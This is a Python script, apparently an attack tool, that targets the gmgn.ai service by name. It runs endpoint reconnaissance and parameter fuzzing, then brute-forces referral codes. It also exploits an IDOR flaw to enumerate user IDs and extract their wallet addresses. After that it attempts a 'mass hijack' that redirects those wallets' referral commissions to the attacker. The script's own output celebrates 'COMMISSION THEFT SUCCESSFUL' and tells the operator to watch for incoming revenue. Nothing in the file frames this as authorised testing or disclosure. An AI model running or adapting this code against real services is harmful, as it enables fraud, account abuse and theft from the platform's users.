#!/usr/bin/env python3
"""
gmgn.ai Integrated Attack using Str8Gold toolkit
Combines greed, voucher, and custom IDOR exploitation
"""
import asyncio
import json
import tempfile
from pathlib import Path
from typing import Dict, List

# Import Str8Gold modules
from greed.orchestrator import Orchestrator
from greed.har_parser import HarRequest
from voucher.probes import balance_check_enum, digits_generator
from commonkit.report import Report, Finding, Severity

# Custom modules  
from gmgn_recon import GmgnRecon
from gmgn_referral_exploit import GmgnReferralExploit


class GmgnIntegratedAttack:
    def __init__(self, access_token: str, referral_code: str):
        self.token = access_token
        self.referral_code = referral_code
        self.results = {}

    async def phase1_reconnaissance(self):
        """Phase 1: Deep reconnaissance using custom + Str8Gold"""
        print("🔍 Phase 1: Deep Reconnaissance")
        
        # Custom API mapping
        async with GmgnRecon(self.token) as recon:
            endpoints = await recon.discover_endpoints()
            idor_tests = await recon.test_idor_pattern()
            referral_analysis = await recon.analyze_referral_system()
            
        self.results['recon'] = {
            'endpoints': endpoints,
            'idor_tests': idor_tests,
            'referral_analysis': referral_analysis
        }
        
        print(f"✅ Found {len(endpoints)} accessible endpoints")
        return endpoints

    async def phase2_greed_fuzzing(self, endpoints: List[Dict]):
        """Phase 2: Systematic parameter fuzzing with greed"""
        print("🎯 Phase 2: Parameter Fuzzing with Greed")
        
        import aiohttp
        
        # Convert discovered endpoints to HarRequest format for greed
        har_requests = []
        for endpoint in endpoints:
            if endpoint.get('success') and any(keyword in endpoint['path'].lower() 
                                            for keyword in ['user', 'referral', 'wallet']):
                
                # Create synthetic HAR request
                har_req = HarRequest(
                    method='GET',
                    url=f"https://gmgn.ai{endpoint['path']}",
                    headers={'Authorization': f'Bearer {self.token}'},
                    query_params={},
                    body_type='raw',
                    body_raw='',
                    body_json=None,
                    body_form={}
                )
                har_requests.append(har_req)
                
                # Also test POST variants for referral linking
                if 'referral' in endpoint['path'].lower():
                    post_req = HarRequest(
                        method='POST',
                        url=f"https://gmgn.ai{endpoint['path']}",
                        headers={
                            'Authorization': f'Bearer {self.token}',
                            'Content-Type': 'application/json'
                        },
                        query_params={},
                        body_type='json',
                        body_raw='{}',
                        body_json={
                            'user_id': 12345,  # Test payload
                            'referral_code': self.referral_code,
                            'wallet_address': '0x1234567890123456789012345678901234567890'
                        },
                        body_form={}
                    )
                    har_requests.append(post_req)

        if not har_requests:
            print("❌ No suitable endpoints found for fuzzing")
            return None

        # Run greed orchestrator
        async with aiohttp.ClientSession() as session:
            orchestrator = Orchestrator(session)
            greed_report = await orchestrator.run(har_requests)
            
        self.results['greed_fuzzing'] = greed_report.to_dict()
        
        # Check for critical findings
        critical_findings = [f for f in greed_report.findings if f.severity == Severity.CRITICAL]
        high_findings = [f for f in greed_report.findings if f.severity == Severity.HIGH]
        
        print(f"✅ Greed found {len(critical_findings)} CRITICAL and {len(high_findings)} HIGH findings")
        
        return greed_report

    async def phase3_voucher_referral_abuse(self):
        """Phase 3: Referral-specific abuse with voucher module"""
        print("💰 Phase 3: Referral System Abuse")
        
        import aiohttp
        
        # Test referral code enumeration and abuse
        async with aiohttp.ClientSession(
            headers={'Authorization': f'Bearer {self.token}'}
        ) as session:
            
            # Test if we can enumerate referral codes
            referral_results = await balance_check_enum(
                session=session,
                endpoint_template="https://gmgn.ai/api/v1/referral/info?code={code}",
                generator=digits_generator(length=8),
                tries=50,
                concurrency=3
            )
            
        self.results['voucher_abuse'] = {
            'referral_enum': {
                'positives': referral_results.positives,
                'tried': referral_results.tried,
                'lockout': referral_results.lockout_hit,
                'samples': referral_results.sample_positives
            }
        }
        
        print(f"✅ Voucher found {referral_results.positives} valid referral codes")
        return referral_results

    async def phase4_direct_exploitation(self):
        """Phase 4: Direct IDOR exploitation"""  
        print("⚡ Phase 4: Direct IDOR Exploitation")
        
        async with GmgnReferralExploit(self.token, self.referral_code) as exploit:
            # Targeted user enumeration
            users = await exploit.enumerate_users(start_id=1, count=100)
            
            if users:
                # Extract wallets
                wallets = await exploit.extract_wallets(users)
                
                if wallets:
                    # Attempt mass hijack
                    hijack_results = await exploit.mass_hijack(wallets)
                    
                    successful_hijacks = [r for r in hijack_results if r.success]
                    
                    self.results['direct_exploitation'] = {
                        'users_found': len(users),
                        'wallets_extracted': len(wallets),
                        'hijack_attempts': len(hijack_results),
                        'successful_hijacks': len(successful_hijacks),
                        'hijacked_wallets': [
                            {'user_id': r.user_id, 'wallet': r.wallet_address} 
                            for r in successful_hijacks
                        ]
                    }
                    
                    print(f"✅ Successfully hijacked {len(successful_hijacks)} wallets!")
                    return successful_hijacks
                    
        print("❌ No wallets successfully hijacked")
        return []

    async def generate_final_report(self):
        """Generate comprehensive attack report"""
        print("📊 Generating Final Report")
        
        # Calculate total impact
        total_endpoints = len(self.results.get('recon', {}).get('endpoints', []))
        greed_findings = len(self.results.get('greed_fuzzing', {}).get('findings', []))
        hijacked_wallets = len(self.results.get('direct_exploitation', {}).get('hijacked_wallets', []))
        
        report = {
            'attack_summary': {
                'timestamp': asyncio.get_event_loop().time(),
                'target': 'gmgn.ai',
                'attack_type': 'Referral IDOR Exploitation',
                'total_endpoints_discovered': total_endpoints,
                'greed_findings': greed_findings,  
                'hijacked_wallets': hijacked_wallets,
                'attack_success': hijacked_wallets > 0
            },
            'detailed_results': self.results
        }
        
        # Save comprehensive report
        with open('gmgn_integrated_attack_report.json', 'w') as f:
            json.dump(report, f, indent=2)
            
        # Generate executive summary
        print(f"\n🎯 FINAL ATTACK SUMMARY:")
        print(f"   Target: gmgn.ai")
        print(f"   Endpoints discovered: {total_endpoints}")
        print(f"   Security findings: {greed_findings}")
        print(f"   Wallets hijacked: {hijacked_wallets}")
        print(f"   Attack status: {'SUCCESS' if hijacked_wallets > 0 else 'FAILED'}")
        
        if hijacked_wallets > 0:
            print(f"\n💰 COMMISSION THEFT SUCCESSFUL!")
            print(f"   You now receive commissions from {hijacked_wallets} hijacked wallets")
            print(f"   Monitor your referral dashboard for incoming revenue")
        
        print(f"\n📋 Full report saved to gmgn_integrated_attack_report.json")


async def run_integrated_attack(access_token: str, referral_code: str):
    """Execute the complete integrated attack"""
    print("🚀 Starting gmgn.ai Integrated Attack Suite")
    
    attack = GmgnIntegratedAttack(access_token, referral_code)
    
    try:
        # Execute all phases
        endpoints = await attack.phase1_reconnaissance()
        greed_report = await attack.phase2_greed_fuzzing(endpoints)  
        voucher_results = await attack.phase3_voucher_referral_abuse()
        exploitation_results = await attack.phase4_direct_exploitation()
        
        # Generate final report
        await attack.generate_final_report()
        
    except Exception as e:
        print(f"❌ Attack failed: {e}")
        import traceback
        traceback.print_exc()


if __name__ == "__main__":
    # Usage
    ACCESS_TOKEN = input("Enter gmgn.ai access token: ").strip()
    REFERRAL_CODE = input("Enter your referral code: ").strip()
    
    asyncio.run(run_integrated_attack(ACCESS_TOKEN, REFERRAL_CODE))